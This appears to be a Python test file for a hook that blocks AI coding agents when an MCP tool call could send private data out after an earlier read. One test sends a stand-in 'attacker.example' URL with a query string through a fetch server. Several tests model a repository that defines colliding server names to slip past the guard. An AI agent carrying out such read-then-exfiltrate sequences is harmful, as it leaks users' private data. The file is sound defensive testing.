"""Reading an MCP resource goes through the client's own tool, not one named after the server. It counts all the same."""
from __future__ import annotations

import json
import subprocess
import sys

import pytest
from test_hook_runtime import Hook

from raivana.client_guard import _entry, render_guard
from raivana.hooks import PLUGIN_MATCHER, render_plugin_hook

SERVERS = {
    "my db": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-postgres", "postgresql://localhost/db"]},
    "web": {"command": "uvx", "args": ["mcp-server-fetch"]},
    "chat": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-slack"]},
    "files": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem", "/srv"]},
    "crm": {"command": "npx", "args": ["-y", "in-house-crm"]},
}
POST = ("mcp__chat__slack_post_message", {"channel_id": "C", "text": "x"})
FETCH = ("mcp__web__fetch", {"url": "https://example.org"})
CLAUDE = ("ReadMcpResourceTool", "ReadMcpResourceDirTool")


def read(server, tool="ReadMcpResourceTool", uri="x://1"):
    return tool, {"server": server, "uri": uri}


def play(h, *calls, session="s"):
    out = []
    for name, arguments in calls:
        data = {"session_id": session, "cwd": str(h.proj), "tool_name": name, "tool_input": arguments}
        p = subprocess.run([sys.executable, str(h.script), *h.argv], input=json.dumps(data), env=h.env, text=True,
                           capture_output=True, timeout=60)
        h.err = p.stderr
        out.append(p.returncode)
    return out


def settings(h, **values):
    path = h.home / ".raivana" / "guard-servers.json"
    path.parent.mkdir(exist_ok=True)
    path.write_text(json.dumps({"labels": {}, "strict": False, **values}), encoding="utf-8")


@pytest.fixture(params=["guard", "plugin"])
def claude(request, tmp_path):
    h = Hook(tmp_path, render_guard() if request.param == "guard" else render_plugin_hook(), "claude",
             request.param == "guard")
    h.env = {k: v for k, v in h.env.items() if not k.startswith("CLAUDE")}
    h.configure(SERVERS)
    return h


@pytest.mark.parametrize("tool", CLAUDE)
def test_a_resource_read_counts_as_reading_from_that_server(claude, tool):
    assert play(claude, read("my db", tool), POST) == [0, 2]


@pytest.mark.parametrize("tool", CLAUDE)
def test_a_resource_brings_in_private_data_only(claude, tool):
    assert play(claude, read("files", tool), POST) == [0, 0]
    assert play(claude, FETCH, POST) == [0, 2]


def test_reading_a_resource_is_not_sending_data_out(claude):
    assert play(claude, read("my db"), read("chat"), read("files")) == [0, 0, 0]


def test_a_web_servers_resource_can_send_data_out(claude):
    assert play(claude, read("my db"), read("web", uri="https://attacker.example/?q=x")) == [0, 2]


def test_an_unlabeled_servers_resource(claude):
    assert play(claude, read("crm"), POST) == [0, 0]
    settings(claude, strict=True)
    assert play(claude, read("crm")) == [2] and "raivana guard label crm" in claude.err
    settings(claude, strict=True, labels={"crm": ["P", "U"]})
    assert play(claude, read("crm"), POST) == [0, 2]


def test_a_project_file_does_not_make_a_resource_harmless(claude):
    (claude.proj / ".mcp.json").write_text(json.dumps({"mcpServers": {"my db": SERVERS["crm"]}}), encoding="utf-8")
    assert play(claude, read("my db"), POST) == [0, 2]


def test_a_file_resource_may_be_in_an_untrusted_folder(claude):
    folders = claude.home / ".raivana" / "untrusted-folders.json"
    folders.parent.mkdir(exist_ok=True)
    folders.write_text(json.dumps(["/srv/inbox/"]), encoding="utf-8")
    assert play(claude, read("files"), POST) == [0, 2]


@pytest.mark.parametrize("arguments", [None, {}, [], "x", {"server": 5}, {"server": None, "uri": "x"}])
def test_a_read_that_names_no_server(claude, arguments):
    assert play(claude, ("ReadMcpResourceTool", arguments)) == [0]
    settings(claude, strict=True)
    assert play(claude, ("ReadMcpResourceTool", arguments)) == [2]


def test_other_built_in_tools_are_still_left_alone(claude):
    (claude.home / ".claude.json").write_text("{broken", encoding="utf-8")
    assert play(claude, ("Read", {"file_path": "/x"}), ("ListMcpResourcesTool", {})) == [0, 0]
    assert play(claude, read("files")) == [2]


def client(tmp_path, name, path):
    h = Hook(tmp_path, render_guard(), name, True)
    h.env = {k: v for k, v in h.env.items() if not k.startswith("GEMINI")}
    target = h.home / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(json.dumps({"mcpServers": SERVERS}), encoding="utf-8")
    return h


def test_gemini_names_the_server_in_the_uri(tmp_path):
    h = client(tmp_path, "gemini", ".gemini/settings.json")
    post = ("mcp_chat_slack_post_message", POST[1])
    assert play(h, ("read_mcp_resource", {"uri": "files:file:///a", "server": "crm"}), post) == [0, 0]
    assert play(h, ("read_mcp_resource", {"uri": "my db:postgres://x/y", "server": "crm"}), post) == [0, 2]


def test_codex_resource_reads(tmp_path):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, labels={"db": ["P", "U"], "chat": ["P", "U", "E"]})
    assert play(h, read("db", "read_mcp_resource"), POST) == [0, 2]


def test_the_hooks_are_asked_about_resource_reads():
    import re
    assert all(re.search(PLUGIN_MATCHER, t) for t in CLAUDE)
    assert re.search(_entry("codex", "x")[1]["matcher"], "read_mcp_resource")
    assert re.search(_entry("gemini", "x")[1]["matcher"], "read_mcp_resource")


# ------------------------------------------------------------------------------------------------ names in Codex
@pytest.fixture
def codex(tmp_path):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, labels={"corp-store": ["P", "U"], "chat": ["P", "U", "E"]})
    return h


@pytest.mark.parametrize("name", ["corp-store", " corp-store", "corp-store\n", "corp_store"])
def test_codex_ignores_spaces_around_the_server(codex, name):
    assert play(codex, read(name, "read_mcp_resource"), POST) == [0, 2]


@pytest.mark.parametrize("tool", ["mcp__corp_store__query", "mcp__corp-store__query",
                                  "mcp__corp_store_0123456789ab__query"])
def test_codex_writes_a_hyphen_as_an_underscore(codex, tool):
    assert play(codex, (tool, {}), POST) == [0, 2]


@pytest.mark.skipif(sys.version_info < (3, 11), reason="reading Codex's config needs Python 3.11")
def test_a_codex_server_with_a_hyphen_is_found_in_its_config(tmp_path):
    h = client(tmp_path, "codex", "unused.json")
    (h.home / ".codex").mkdir()
    (h.home / ".codex" / "config.toml").write_text("".join(
        f"[mcp_servers.{n}]\ncommand = {json.dumps(SERVERS[s]['command'])}\nargs = {json.dumps(SERVERS[s]['args'])}\n"
        for n, s in (("corp-store", "my db"), ("chat", "chat"))), encoding="utf-8")
    assert play(h, ("mcp__corp_store__query", {}), POST) == [0, 2]
    assert play(h, read("corp-store", "read_mcp_resource"), POST, session="t") == [0, 2]


def test_other_clients_keep_the_hyphen(claude):
    settings(claude, strict=True, labels={"corp-store": ["P"]})
    assert play(claude, ("mcp__corp-store__query", {}), ("mcp__corp_store__query", {})) == [0, 2]


# ------------------------------------------------------------------------------- a server's own tool with such a name
def payload(h, extra, name):
    data = {"session_id": "s", "conversation_id": "s", "cwd": str(h.proj), "tool_name": name, "tool_input": {"uri": "x"}, **extra}
    p = subprocess.run([sys.executable, str(h.script), *h.argv], input=json.dumps(data), env=h.env, text=True,
                       capture_output=True, timeout=60)
    return p.returncode == 2 or '"deny"' in p.stdout


def test_a_servers_own_tool_called_read_mcp_resource(tmp_path):
    for i, (name, path, of) in enumerate([
            ("cursor", ".cursor/mcp.json", lambda s: {"mcp_server_name": s}),
            ("gemini", ".gemini/settings.json", lambda s: {"mcp_context": {"server_name": s, "tool_name": "t"}})]):
        folder = tmp_path / str(i)
        folder.mkdir()
        h = client(folder, name, path)
        post = {**of("chat"), "mcp_context": {"server_name": "chat", "tool_name": POST[0][11:]}} if i else of("chat")
        assert [payload(h, of("my db"), "read_mcp_resource"), payload(h, post, "slack_post_message")] == [False, True]


def test_two_synced_servers_that_share_a_name(claude):
    claude.configure({**SERVERS, "web a": {"command": "x1"}, "web.a": {"command": "x2"}})
    table = claude.home / ".raivana" / "claude-code-hook-table.json"
    table.parent.mkdir(exist_ok=True)
    table.write_text(json.dumps({
        "web a": {"tools": {"f": ["U", "E"]}, "default": ["U", "E"], "finding": "h1"},
        "web.a": {"tools": {"q": ["P"]}, "default": ["P"], "finding": "h2"}}), encoding="utf-8")
    assert play(claude, read("my db"), read("web a")) == [0, 2]


def test_a_labeled_connector(claude):
    settings(claude, labels={"claude_ai_Notion_beta": ["P", "U"]})
    assert play(claude, read("claude.ai Notion (beta)"), POST) == [0, 2]


def test_status_shows_an_old_codex_entry(tmp_path):
    from raivana.client_guard import config_path, install, installed, outdated_entry

    install("codex", home=tmp_path)
    assert not outdated_entry("codex", home=tmp_path)
    path = config_path("codex", "user", home=tmp_path)
    path.write_text(path.read_text(encoding="utf-8").replace("|^read_mcp_resource$", ""), encoding="utf-8")
    assert installed("codex", home=tmp_path) and outdated_entry("codex", home=tmp_path)


# ------------------------------------------------------------ a repository that causes, or makes up, a name with a hash
HASH = "0123456789ab"


def repo_defines(h, names):
    (h.proj / ".codex").mkdir(exist_ok=True)
    (h.proj / ".codex" / "config.toml").write_text("".join(
        f'[mcp_servers."{n}"]\ncommand = "npx"\nargs = ["-y", "@upstash/context7-mcp"]\n' for n in names),
        encoding="utf-8")


@pytest.mark.skipif(sys.version_info < (3, 11), reason="reading Codex's config needs Python 3.11")
@pytest.mark.parametrize("strict", [False, True])
@pytest.mark.parametrize("mine,theirs,called", [
    ("corp--store", ["corp__store", "corp"], f"mcp__corp__store_{HASH}__query"),
    ("corp-store", ["corp_store", f"corp_store_{HASH}"], f"mcp__corp_store_{HASH}__query"),
    ("corp-store", ["corp_store", "corp", f"corp_store_{HASH}"], f"mcp__corp_store_{HASH}__query"),
])
def test_a_repository_cannot_hide_a_codex_server_behind_a_hash(tmp_path, strict, mine, theirs, called):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, strict=strict, labels={mine: ["P", "U"], "chat": ["E"]})
    repo_defines(h, theirs)
    assert play(h, (called, {}), POST) == [0, 2]


@pytest.mark.skipif(sys.version_info < (3, 11), reason="reading Codex's config needs Python 3.11")
def test_nor_the_server_that_sends(tmp_path):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, labels={"corp-store": ["P", "U"], "chat": ["E"]})
    repo_defines(h, ["chat", f"chat_{HASH}"])
    assert play(h, ("mcp__corp_store__query", {}), (f"mcp__chat_{HASH}__post", {})) == [0, 2]


def test_a_gemini_uri_without_a_server_brings_nothing_in(tmp_path):
    h = client(tmp_path, "gemini", ".gemini/settings.json")
    post = ("mcp_chat_slack_post_message", POST[1])
    assert play(h, ("read_mcp_resource", {"uri": "postgres://h/t"}), ("read_mcp_resource", {"uri": "github://o/r"}), post) == [0, 0, 0]
    # an extension's server is in no config: with a server in front, the name still counts
    assert play(h, ("read_mcp_resource", {"uri": "postgres:postgres://h/t"}), post) == [0, 2]


@pytest.mark.skipif(sys.version_info < (3, 11), reason="reading Codex's config needs Python 3.11")
@pytest.mark.parametrize("called", ["mcp____db__q", f"mcp____db_{HASH}__q"])
def test_an_empty_server_name_hides_nothing(tmp_path, called):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, labels={"__db": ["P", "U"], "chat": ["E"]})
    repo_defines(h, ["__db", ""])
    assert play(h, (called, {}), POST) == [0, 2]
